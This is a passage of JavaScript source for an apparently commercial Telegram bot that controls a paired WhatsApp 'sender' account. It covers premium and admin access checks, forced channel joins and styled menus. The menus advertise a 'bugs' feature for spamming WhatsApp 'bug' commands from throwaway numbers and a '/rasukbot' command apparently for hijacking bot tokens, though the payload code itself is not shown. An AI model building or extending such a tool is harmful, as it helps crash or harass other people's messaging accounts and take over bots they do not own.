        const checks = premGroups.map(gid =>
            isStillInGroup(ctx.telegram, gid, userId)
                .then(isIn => ({ gid, isIn }))
                .catch(() => ({ gid, isIn: null }))
        );
        const results = await Promise.all(checks);
        const found = results.find(r => r.isIn === true);
        if (found) {
            syncGroupPremiumForUser(ctx.telegram, ctx.from).catch(() => {});
            return true;
        }
    } catch (_) {}

    return false;
}

const checkPremiumOnly = async (ctx, next) => {
    if (await _resolveAccess(ctx)) return next();
    return ctx.reply('❌ ☇ Akses ditolak. Command ini hanya untuk pengguna premium.\n\n💡 Minta admin bot untuk menambahkan akses premium kamu.');
};

const checkAllPremium = async (ctx, next) => {
    if (await _resolveAccess(ctx)) return next();
    return ctx.reply('🚫 Fitur ini hanya untuk pengguna atau grup premium.');
};

// ==================== MIDDLEWARE: ADMIN ATAU PREMIUM ====================
/**
 * Lolos jika user adalah:
 *  - Owner
 *  - Admin bot (adminList)
 *  - Premium user aktif
 *  - Member grup premium aktif
 * Selain itu → ditolak.
 */
const checkAdminOrPremium = async (ctx, next) => {
    try {
        const user = ctx.from;
        if (!user) return ctx.reply('❌ ☇ Tidak dapat mengidentifikasi pengguna.');

        const uid = String(user.id);

        // 1) Owner
        if (uid === String(ownerID)) return next();

        // 2) Admin bot
        loadAdmins();
        if (adminList.includes(uid)) return next();

        // 3) Premium / grup premium
        if (await _resolveAccess(ctx)) return next();

        return ctx.reply(
            '🚫 ☇ *Akses Ditolak*\n\n' +
            'Command ini hanya untuk *Admin* atau *Premium user*.\n\n' +
            '💡 Minta owner untuk menambahkan kamu sebagai admin (`/addadmin`) ' +
            'atau premium (`/addprem`).',
            { parse_mode: 'Markdown' }
        );
    } catch (e) {
        console.error('[checkAdminOrPremium]', e.message);
        return ctx.reply('❌ ☇ Terjadi kesalahan saat memeriksa akses.');
    }
};

// ==================== COMMANDS ====================

bot.command("addsender", async (ctx) => {
   if (ctx.from.id != ownerID) {
        return ctx.reply("⛔ Fitur ini hanya untuk admin dan owner");
    }
    
  const args = ctx.message.text.split(" ")[1];
  if (!args) return ctx.reply("❌ Format perintah salah. Gunakan: /addsender <nomor_wa>");

  const phoneNumber = args.replace(/[^0-9]/g, "");
  if (!phoneNumber) return ctx.reply("❌ Gagal melakukan pairing. Pastikan nomor WhatsApp valid dan dapat menerima SMS.");

  try {
    if (!sock) return ctx.reply("❌ ☇ Socket belum siap, coba lagi nanti");
    if (sock.authState.creds.registered) {
      return ctx.reply(`WhatsApp sudah terhubung. Tidak perlu pairing lagi.`);
    }

    const code = await sock.requestPairingCode(phoneNumber, "IKYY1234");
    const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;  

    const pairingMenu = `\`\`\`
⬡═―—⊱ ⎧ COLLAB ⎭ ⊰―—═⬡
⌑ Number: ${phoneNumber}
⌑ Pairing Code: ${formattedCode}
⌑ Type: Not Connected
╘═——————————————═⬡
\`\`\``;

    const sentMsg = await ctx.replyWithPhoto(thumbnailUrl, {  
      caption: pairingMenu,  
      parse_mode: "Markdown"  
    });  

    lastPairingMessage = {  
      chatId: ctx.chat.id,  
      messageId: sentMsg.message_id,  
      phoneNumber,  
      pairingCode: formattedCode
    };

  } catch (err) {
    console.error(err);
  }
});

bot.command("setcd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    const args = ctx.message.text.split(" ");
    const seconds = parseInt(args[1]);
    if (isNaN(seconds) || seconds < 0) return ctx.reply("🪧 ☇ Format: /setcd 5");
    cooldown = seconds
    saveCooldown(seconds)
    ctx.reply(`✅ ☇ Cooldown berhasil diatur ke ${seconds} detik`);
});

bot.command("resetsession", async (ctx) => {
  if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;
    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }
    if (deleted) {
      await ctx.reply("✅ ☇ Session berhasil dihapus, panel akan restart");
      setTimeout(() => process.exit(1), 2000);
    } else {
      ctx.reply("🪧 ☇ Tidak ada folder session yang ditemukan");
    }
  } catch (err) {
    console.error(err);
    ctx.reply("❌ ☇ Gagal menghapus session");
  }
});

bot.command('addadmin', async (ctx) => {
    if (ctx.from.id.toString() !== ownerID.toString()) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    const args = ctx.message.text.split(' ');
    let userId = args[1];
    if (!userId && ctx.message.reply_to_message) userId = ctx.message.reply_to_message.from.id.toString();
    if (!userId) return ctx.reply("🪧 ☇ Format: /addadmin 12345678\nAtau reply ke pesan user yang ingin dijadikan admin.");
    userId = userId.toString();
    if (userId === ownerID.toString()) return ctx.reply("ℹ️ Owner tidak perlu didaftarkan sebagai admin.");
    loadAdmins();
    if (adminList.includes(userId)) return ctx.reply(`✅ User ${userId} sudah menjadi admin.`);
    addAdmin(userId);
    return ctx.reply(`✅ User ${userId} berhasil ditambahkan sebagai admin.`);
});

bot.command('deladmin', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    const args = ctx.message.text.split(" ");
    if (args.length < 2) return ctx.reply("🪧 ☇ Format: /deladmin 12345678");
    const userId = args[1].toString();
    if (userId === ownerID.toString()) return ctx.reply("❌ ☇ Tidak dapat menghapus pemilik utama");
    loadAdmins();
    if (!adminList.includes(userId)) return ctx.reply(`⚠️ User ${userId} tidak ada dalam daftar admin.`);
    removeAdmin(userId);
    ctx.reply(`✅ ☇ ${userId} telah berhasil dihapus dari daftar admin`);
});

// ==================== HELPER COMMAND PREMIUM ====================
const parseCmdArgs = (ctx) => (ctx.message?.text || '').trim().split(/\s+/).slice(1);
const parseDurationDays = (raw, fallback = 30) => {
    if (raw === undefined) return fallback;
    const n = parseInt(raw, 10);
    return isNaN(n) || n <= 0 ? null : n;
};
const isGroupChat = (ctx) => ctx.chat?.type === 'group' || ctx.chat?.type === 'supergroup';
const displayName = (user) =>
    user.username ? `@${user.username}` : [user.first_name, user.last_name].filter(Boolean).join(' ') || String(user.id);

const resolveTarget = (ctx, args) => {
    if (args[0] && /^\d{5,}$/.test(args[0])) {
        return { userId: args[0], rest: args.slice(1), label: args[0] };
    }
    const r = ctx.message?.reply_to_message;
    if (r && r.from && !r.forum_topic_created) {
        if (r.from.is_bot) return { error: "❌ ☇ Tidak bisa dipakai untuk bot" };
        const id = String(r.from.id);
        return { userId: id, rest: args, label: `${id} (${displayName(r.from)})` };
    }
    return { error: null };
};

bot.command('addprem', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    const t = resolveTarget(ctx, parseCmdArgs(ctx));
    if (!t.userId) return ctx.reply(t.error || "🪧 ☇ Format:\n↯ /addprem 12345678 30d\n↯ Reply user lalu kirim /addprem 30d");
    const duration = parseDurationDays(t.rest[0]);
    if (duration === null) return ctx.reply("🪧 ☇ Durasi harus berupa angka dalam hari, contoh: 30d");
    const expiryDate = addpremUser(t.userId, duration);
    forgetGroupGrant(t.userId);
    ctx.reply(`✅ ☇ ${t.label} berhasil ditambahkan sebagai pengguna premium sampai ${expiryDate}`);
});

bot.command('delprem', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    const t = resolveTarget(ctx, parseCmdArgs(ctx));
    if (!t.userId) return ctx.reply(t.error || "🪧 ☇ Format:\n↯ /delprem 12345678\n↯ Reply user lalu kirim /delprem");
    if (!loadPremiumUsers()[t.userId]) return ctx.reply(`🪧 ☇ ${t.label} tidak ada dalam daftar pengguna premium`);
    removePremiumUser(t.userId);
    forgetGroupGrant(t.userId);
    ctx.reply(`✅ ☇ ${t.label} telah berhasil dihapus dari daftar pengguna premium`);
});

bot.command('addpremgrup', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    if (!isGroupChat(ctx)) return ctx.reply("🪧 ☇ Command ini hanya bisa dipakai di dalam grup");
    const duration = parseDurationDays(parseCmdArgs(ctx)[0]);
    if (duration === null) return ctx.reply("🪧 ☇ Durasi harus berupa angka dalam hari, contoh: /addpremgrup 30d");
    try {
    const groupId = String(ctx.chat.id);
    const newGroup = addPremGroup(groupId);
    trackGroupMember(groupId, ctx.from);
    try {
        const admins = await ctx.telegram.getChatAdministrators(ctx.chat.id);
        for (const a of admins) trackGroupMember(groupId, a.user);
    } catch (e) {
        console.error('[addpremgrup] gagal ambil admin grup:', e.message);
    }
    const ids = new Set(getGroupMembers()[groupId] || []);
    ids.delete(String(ownerID));
    const data = loadPremiumUsers();
    const grants = getGroupGrants();
    const granted = new Set(grants[groupId] || []);
    const elsewhere = grantedInOtherGroups(grants, groupId);
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');
    let added = 0, skipped = 0;
    for (const id of ids) {
        if (isPremValueActive(data[id])) {
            if (elsewhere.has(id)) granted.add(id);
            skipped++;
            continue;
        }
        data[id] = expiryDate;
        granted.add(id);
        added++;
    }
    savePremiumUsers(data);
    grants[groupId] = [...granted];
    writeJsonObject(GROUP_GRANTS_FILE, grants);
    const meta = readJsonObject(GROUP_META_FILE);
    meta[groupId] = { expiry: expiryDate };
    writeJsonObject(GROUP_META_FILE, meta);
    ctx.reply(
        `🎉 ${newGroup ? 'Grup ini sekarang premium' : 'Grup ini sudah premium, data member diperbarui'}\n` +
        `👥 Member terdeteksi: ${ids.size}\n` +
        `✅ Premium baru: ${added} (sampai ${expiryDate})\n` +
        `⏭️ Sudah premium, dilewati: ${skipped}\n\n` +
        `ℹ️ Member yang join setelah ini otomatis premium sampai ${expiryDate}, dan dicabut otomatis jika keluar dari grup. ` +
        `Member lama yang belum terdeteksi otomatis dapat premium saat pertama kali memakai command bot (di grup maupun private).`
    );
    } catch (e) {
        console.error('[addpremgrup] error:', e.message);
        ctx.reply(`❌ Terjadi error saat proses addpremgrup: ${e.message}`);
    }
});

bot.command('delpremgrup', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    if (!isGroupChat(ctx)) return ctx.reply("🪧 ☇ Command ini hanya bisa dipakai di dalam grup");
    const groupId = String(ctx.chat.id);
    const hadGroup = delPremGroup(groupId);
    const grants = getGroupGrants();
    const list = Array.isArray(grants[groupId]) ? grants[groupId] : [];
    const keep = grantedInOtherGroups(grants, groupId);
    const data = loadPremiumUsers();
    let removed = 0;
    for (const id of list) {
        if (keep.has(String(id))) continue;
        if (data[id]) { delete data[id]; removed++; }
    }
    if (removed) savePremiumUsers(data);
    delete grants[groupId];
    writeJsonObject(GROUP_GRANTS_FILE, grants);
    const meta = readJsonObject(GROUP_META_FILE);
    if (meta[groupId]) { delete meta[groupId]; writeJsonObject(GROUP_META_FILE, meta); }
    if (!hadGroup && list.length === 0) return ctx.reply("🪧 ☇ Grup ini tidak ada dalam daftar premium");
    ctx.reply(
        `✅ ☇ Grup ini berhasil dihapus dari daftar premium\n` +
        `👥 Premium member yang dicabut: ${removed}\n` +
        `ℹ️ Premium yang ditambahkan manual lewat /addprem tidak ikut dicabut.`
    );
});

// ==================== WAJIB JOIN CHANNEL: HELPER ====================
let fjConfig;
const fjCache = new Map();
const FJ_TTL_MS = 3000;
let fjLastOwnerAlert = 0;

const escHtml = (t) => String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

async function getForceJoin() {
    if (fjConfig === undefined) {
        const db = await loadDB();
        fjConfig = db.forceJoin && db.forceJoin.chatId ? db.forceJoin : null;
    }
    return fjConfig;
}

async function setForceJoin(cfg) {
    const db = await loadDB();
    if (cfg) db.forceJoin = cfg; else delete db.forceJoin;
    await saveDB(db);
    fjConfig = cfg || null;
    fjCache.clear();
}

function fjHandleMemberUpdate(cm) {
    try {
        if (!fjConfig || String(cm.chat?.id) !== String(fjConfig.chatId)) return;
        const st = cm.new_chat_member?.status;
        const stillIn = ['member', 'administrator', 'creator'].includes(st) ||
                        (st === 'restricted' && cm.new_chat_member?.is_member);
        if (!stillIn) fjCache.delete(`${fjConfig.chatId}:${cm.new_chat_member?.user?.id}`);
    } catch (_) {}
}

async function fjNotifyOwner(telegram, text, force = false) {
    if (!force && Date.now() - fjLastOwnerAlert < 30 * 60 * 1000) return;
    fjLastOwnerAlert = Date.now();
    try { await telegram.sendMessage(ownerID, text); } catch (_) {}
}

function fjHandleBotStatus(telegram, mcm) {
    try {
        if (!fjConfig || String(mcm.chat?.id) !== String(fjConfig.chatId)) return;
        const st = mcm.new_chat_member?.status;
        if (st === "administrator" || st === "creator") return;
        fjNotifyOwner(
            telegram,
            `⚠️ Bot tidak lagi admin di channel wajib join "${fjConfig.title}" (status: ${st}).\n` +
            `Selama itu semua user diloloskan sementara. Jadikan bot admin lagi atau jalankan /setch off.`,
            true
        );
    } catch (_) {}
}

async function fjIsMember(telegram, fj, userId) {
    const key = `${fj.chatId}:${userId}`;
    const hit = fjCache.get(key);
    if (hit && Date.now() - hit < FJ_TTL_MS) return true;
    try {
        const m = await telegram.getChatMember(fj.chatId, userId);
        const ok = ['creator', 'administrator', 'member'].includes(m.status) ||
                   (m.status === 'restricted' && m.is_member === true);
        if (ok) fjCache.set(key, Date.now()); else fjCache.delete(key);
        return ok;
    } catch (e) {
        const desc = String(e?.description || e?.message || '');
        if (/user not found|PARTICIPANT_ID_INVALID/i.test(desc)) return false;
        console.error('[force-join] gagal cek member:', desc);
        fjNotifyOwner(telegram, `⚠️ Fitur wajib join channel gagal mengecek member (${desc}).\nPastikan bot masih admin di channel "${fj.title}". Selama error, semua user diloloskan sementara.`);
        return true;
    }
}

function fjMarkup(fj) {
    const rows = [];
    if (fj.link) rows.push([{ text: '📢 Join Channel', url: fj.link }]);
    rows.push([{ text: '✅ Saya Sudah Join', callback_data: FJ_CHECK_DATA }]);
    return { inline_keyboard: rows };
}

async function fjSendPrompt(ctx, fj) {
    if (ctx.callbackQuery) {
        try { await ctx.answerCbQuery('🚫 Join channel dulu untuk memakai bot', { show_alert: true }); } catch (_) {}
    }
    return ctx.reply(
        `🚫 <b>Akses Ditolak</b>\n\n` +
        `Kamu wajib join <b>${escHtml(fj.title)}</b> dulu untuk memakai bot ini.\n` +
        `Setelah join, tekan <b>Saya Sudah Join</b> lalu kirim ulang commandmu.\n\n` +
        `<i>Jika kamu keluar dari channel, kamu harus join lagi untuk memakai bot.</i>`,
        { parse_mode: 'HTML', reply_markup: fjMarkup(fj) }
    );
}

async function fjHandleCheck(ctx, fj) {
    const joined = await fjIsMember(ctx.telegram, fj, ctx.from.id);
    if (joined) {
        try { await ctx.answerCbQuery('✅ Verifikasi berhasil, silakan pakai bot'); } catch (_) {}
        if (ctx.chat?.type === 'private') {
            try { await ctx.editMessageText('✅ Verifikasi berhasil! Silakan kirim ulang commandmu.'); } catch (_) {}
        }
    } else {
        try { await ctx.answerCbQuery('❌ Kamu belum join channel', { show_alert: true }); } catch (_) {}
    }
}

// ==================== SETCH COMMAND ====================
bot.command('setch', async (ctx) => {
    if (ctx.from.id.toString() !== ownerID.toString()) return ctx.reply('❌ ☇ Akses hanya untuk pemilik');
    const arg = (ctx.message.text.trim().split(/\s+/)[1] || '').trim();
    const lower = arg.toLowerCase();
    const fj = await getForceJoin();

    if (!arg || lower === 'status') {
        let health = '';
        if (fj) {
            try {
                await ctx.telegram.getChatMember(fj.chatId, ctx.from.id);
                health = `Pengecekan member: ✅ berfungsi\n`;
            } catch (e) {
                health = `Pengecekan member: ⚠️ GAGAL (${e.description || e.message})\nJadikan bot admin di channel agar wajib join berjalan.\n`;
            }
        }
        return ctx.reply(
            `📢 Wajib Join Channel\n\n` +
            (fj ? `Status: ✅ AKTIF\nChannel: ${fj.title}\nID: ${fj.chatId}\n${health}` : `Status: ❌ NONAKTIF\n`) +
            `\nCara pakai:\n↯ /setch @username_channel\n↯ /setch -1001234567890\n↯ /setch off\n\n` +
            `Bot harus jadi admin di channel tersebut.`
        );
    }

    if (['off', 'hapus', 'del', 'delete', 'remove'].includes(lower)) {
        if (!fj) return ctx.reply('🪧 ☇ Wajib join channel memang belum aktif');
        await setForceJoin(null);
        return ctx.reply('✅ ☇ Wajib join channel dinonaktifkan. Semua user bisa memakai bot lagi.');
    }

    let target = arg.replace(/^https?:\/\/(www\.)?(t|telegram)\.me\//i, '').replace(/^@/, '');
    if (/^\+|^joinchat\//i.test(target)) return ctx.reply('🪧 ☇ Link undangan privat tidak bisa dipakai. Gunakan @username atau ID channel (-100...).');
    target = target.split(/[/?]/)[0];
    const isId = /^-?\d+$/.test(target);
    if (!isId && !/^[A-Za-z][A-Za-z0-9_]{3,}$/.test(target)) return ctx.reply('🪧 ☇ Format salah. Contoh: /setch @namachannel atau /setch -1001234567890');

    let chat;
    try {
        chat = await ctx.telegram.getChat(isId ? target : '@' + target);
    } catch (e) {
        return ctx.reply(`❌ ☇ Channel tidak ditemukan atau bot belum masuk ke sana.\n${e.description || e.message}`);
    }
    if (chat.type === 'private') return ctx.reply('❌ ☇ Target harus berupa channel atau grup, bukan chat pribadi.');

    try {
        await ctx.telegram.getChatMember(chat.id, ctx.from.id);
    } catch (e) {
        return ctx.reply(
            `❌ ☇ Bot tidak bisa mengecek member di "${chat.title}".\n` +
            `Jadikan bot sebagai admin di channel tersebut, lalu jalankan /setch lagi.\n${e.description || e.message}`
        );
    }

    let link = chat.username ? `https://t.me/${chat.username}` : (chat.invite_link || null);
    if (!link && fj && String(fj.chatId) === String(chat.id)) link = fj.link || null;
    if (!link) {
        try { link = (await ctx.telegram.createChatInviteLink(chat.id, { name: 'Everleigh Wajib Join' })).invite_link; } catch (_) {}
    }

    await setForceJoin({
        chatId: String(chat.id),
        title: chat.title || chat.username || String(chat.id),
        username: chat.username || null,
        link,
        setAt: Date.now()
    });

    return ctx.reply(
        `✅ ☇ Wajib join channel AKTIF\n📢 ${chat.title}\n🆔 ${chat.id}\n\n` +
        `User wajib join dulu sebelum memakai command bot. Jika user keluar dari channel, mereka harus join lagi.\n` +
        `Owner & admin bot bebas dari kewajiban ini.` +
        (link ? '' : `\n\n⚠️ Link join tidak ditemukan, tombol Join tidak akan tampil.`)
    );
});

// ==================== GCONLY COMMAND ====================
bot.command('gconly', async (ctx) => {
    if (ctx.from.id.toString() !== ownerID.toString()) return ctx.reply('❌ ☇ Akses hanya untuk pemilik');
    const args = ctx.message.text.split(' ')[1]?.toLowerCase()?.trim();

    if (!args || args === 'status') {
        const status = gcOnlyMode
            ? '✅ *ON* — Bot hanya bisa diakses di Grup'
            : '❌ *OFF* — Bot bisa diakses di mana saja';
        return ctx.reply(
            `*╔══════════════════╗*\n*║   🔒 GC ONLY MODE   ║*\n*╚══════════════════╝*\n\n` +
            `📌 Status saat ini: ${status}\n\n📖 *Cara pakai:*\n` +
            `• \`/gconly on\` — Aktifkan mode GC Only\n` +
            `• \`/gconly off\` — Matikan mode GC Only\n` +
            `• \`/gconly status\` — Cek status`,
            { parse_mode: 'Markdown' }
        );
    }

    if (args === 'on') {
        if (gcOnlyMode) return ctx.reply('⚠️ GC Only Mode sudah *ON* dari tadi bro 💀', { parse_mode: 'Markdown' });
        gcOnlyMode = true;
        await saveGcOnly(true);
        return ctx.reply(
            `✅ GC Only Mode: ON\n🔒 Bot sekarang *hanya bisa diakses di Grup*\n` +
            `👤 User yang DM bot akan dibalas: _"Lu Siapa Yapit? 💀"_\n👑 Owner tetap bisa akses via DM`,
            { parse_mode: 'Markdown' }
        );
    }

    if (args === 'off') {
        if (!gcOnlyMode) return ctx.reply('⚠️ GC Only Mode sudah *OFF* dari tadi bro 💀', { parse_mode: 'Markdown' });
        gcOnlyMode = false;
        await saveGcOnly(false);
        return ctx.reply(`✅ *GC Only Mode: OFF*\n\n🔓 Bot sekarang bisa diakses *di mana saja*`, { parse_mode: 'Markdown' });
    }

    return ctx.reply(
        `❓ Argumen tidak valid\n\nGunakan:\n• \`/gconly on\`\n• \`/gconly off\`\n• \`/gconly status\``,
        { parse_mode: 'Markdown' }
    );
});

// ==================== FIX: BLINK / LOADING STATE ====================
const startLoadingChats = new Set();
const blinkIntervals = new Map();
function clearBlink(chatId) {
    const interval = blinkIntervals.get(chatId);
    if (interval) { clearInterval(interval); blinkIntervals.delete(chatId); }
}

// ==================== START COMMAND (DESAIN EVERLEIGH) ====================
bot.start(async (ctx) => {
    cooldown = loadCooldown();
    
    const chatId = ctx.chat.id;
    if (startLoadingChats.has(chatId)) return;
    startLoadingChats.add(chatId);
    
    try {

        const menuMessage = `<blockquote><tg-emoji emoji-id="5767035596895688395">🌟</tg-emoji> нαℓℓσ ωєℓ¢σмє <tg-emoji emoji-id="5258011929993026890">👤</tg-emoji> @${escapeHtml(ctx.from.username || "Tidak ada username")} ηєω ѕ¢яιρт νєяѕιση ¢σℓℓαв єνєяℓяιgн χ ανσι∂ χ тιмє, тєяιмα кαѕιн υ∂αα мєηggυηαкαη ѕ¢яιρт ηєω ιηι, тєяυѕ ѕυρρσят ρяσʝє¢т кє∂υα ιηι, ѕιℓαнкαη gυηαкαη ѕ¢яιρт ѕє¢αяα вαιк вαιк, тєяιмαкαѕιн</blockquote>`;

        const blinkStyles = ["success"];
        let blinkIndex = 0;
        
        function buildKeyboard(style) {
            return [[{ text: "ηєχт мєηυ", callback_data: "menu_start", style: style, icon_custom_emoji_id: "6138423282996617048" }]];
        }

        let sentMsg;
        try {
            sentMsg = await ctx.replyWithPhoto(thumbnailUrl, {
                caption: menuMessage,
                parse_mode: "HTML",
                reply_markup: { inline_keyboard: buildKeyboard(blinkStyles[0]) }
            });
        } catch (e) {

            sentMsg = await ctx.reply(menuMessage, {
                parse_mode: "HTML",
                reply_markup: { inline_keyboard: buildKeyboard(blinkStyles[0]) }
            });
        }

        if (!sentMsg) return;
        const msgId = sentMsg.message_id;

        clearBlink(chatId);
        const interval = setInterval(async () => {
            blinkIndex = (blinkIndex + 1) % blinkStyles.length;
            try {
                await ctx.telegram.editMessageReplyMarkup(chatId, msgId, undefined, {
                    inline_keyboard: buildKeyboard(blinkStyles[blinkIndex])
                });
            } catch (e) {
                clearBlink(chatId);
            }
        }, 3000);
        blinkIntervals.set(chatId, interval);

    } finally {
    if (!blinkIntervals.has(chatId)) clearBlink(chatId);
    startLoadingChats.delete(chatId);
}
});

// ==================== CALLBACK: MENU START ====================
bot.action("menu_start", async (ctx) => {
    await ctx.answerCbQuery().catch(() => {});
    const chatId = ctx.callbackQuery && ctx.callbackQuery.message ? ctx.callbackQuery.message.chat.id : null;
    clearBlink(chatId); // Hentikan efek kedip tombol merah
    
    try {
        const senderStatus = isWhatsAppConnected ? "✅ Terhubung" : "❌ Tidak Terhubung";
        
        const menuMessage = `<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
<blockquote><tg-emoji emoji-id="4969793562569868263">‼️</tg-emoji>｟ 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 ｠
<tg-emoji emoji-id="6267172559851099903">📌</tg-emoji> ID : ${ctx.from.id}
<tg-emoji emoji-id="6267172559851099903">📌</tg-emoji> Username : @${escapeHtml(ctx.from.username || "Tidak ada username")}
<tg-emoji emoji-id="6267256822814480365">❗️</tg-emoji> Koneksi : ${senderStatus}</blockquote>
<blockquote><tg-emoji emoji-id="5258011861273551368">🌘</tg-emoji> ηєω ¢σℓℓαв νєяѕιση <tg-emoji emoji-id="5258011861273551368">🌘</tg-emoji>
  ανσι∂ χ тιмє
         χ 
   єνєяℓєιgнт
∂єν : @ikyymaunikah
       @RyuuuTzyy</blockquote>
`;

        const keyboard = [
            [
                { text: "ᴛᴏᴏʟs", callback_data: "menu_tools", style: "primary", icon_custom_emoji_id: "5462921117423384478" },
                { text: "sᴇᴛᴛɪɴɢs", callback_data: "menu_controls", style: "primary", icon_custom_emoji_id: "5341715473882955310" },
            ],
            [
                { text: "ᴄʜᴀɴɴᴇʟ", url: "https://t.me/scambapalo", style: "danger", icon_custom_emoji_id: "5771695636411847302" }
            ], 
            [
                { text: "ʜᴀʀɢᴀ sᴄʀɪᴘᴛ", callback_data: "menu_support", style: "success", icon_custom_emoji_id: "5388590673937053524" },
                { text: "ʙᴜɢs", callback_data: "menu_bug", style: "success", icon_custom_emoji_id: "5935973359480213803" },
            ],
            [
                { text: "ᴅᴇᴠᴇʟᴏᴘᴇʀ", url: "https://t.me/ikyymaunikah", style: "primary", icon_custom_emoji_id: "5330237710655306682" }
            ]
        ];

        await ctx.editMessageCaption(menuMessage, {
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: keyboard }
        });
    } catch (error) {
        console.error("Error in menu_start:", error.message);
    }
});

bot.action("menu_tools", async (ctx) => {
    try {
        const toolsMenu = `
<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
━━━━━━━━━━━━━━━━━━━━━━
<blockquote expandable>｟ 𝐓𝐎𝐎𝐋𝐒 𝐌𝐄𝐍𝐔 ｠
♧ /tiktokdl - Download Video TikTok
♧ /igdl - Download Video Instagram
♧ /spotify - Cari Lagu Via Spotify
♧ /rasukbot - Rasuk Bot Token</blockquote>
`;
        const keyboard = [[{ text: "ʙᴀᴄᴋ", callback_data: "menu_start", style: "danger", icon_custom_emoji_id: "5416041192905265756" }]];
        await ctx.editMessageCaption(toolsMenu, { parse_mode: "HTML", reply_markup: { inline_keyboard: keyboard } });
    } catch (error) {
        console.error("Error in menu_tools:", error.message);
    }
    await ctx.answerCbQuery();
});

bot.action("menu_qoutes", async (ctx) => {
    try {
        const qoutesMenu = `
<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
━━━━━━━━━━━━━━━━━━━━━━
<blockquote>｟ 𝐏𝐄𝐍𝐉𝐄𝐋𝐀𝐒𝐀𝐍 𝐌𝐄𝐍𝐔 ｠
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Nokos Old Jamin Aman 100%
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Nokos Fresh Wajib Save 75%
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Nokos Old Bebas Spam All Command Bugs
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Nokos Fresh Jeda Command Minimal 30-45 Detik
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Jika Tidak Bisa Melakukan Pairing Berarti Sender Kalian Mengalami Ban Pairing
<tg-emoji emoji-id="5463346198926612431">🖤</tg-emoji> Jika Bugs Tidak Work Kemungkinan Sender Kalian Mengalami Soft Banned</blockquote>
`;
        const keyboard = [
    [
        { text: "ʙᴜɢs", callback_data: "menu_bug", style: "primary", icon_custom_emoji_id: "5897659291967426441" },
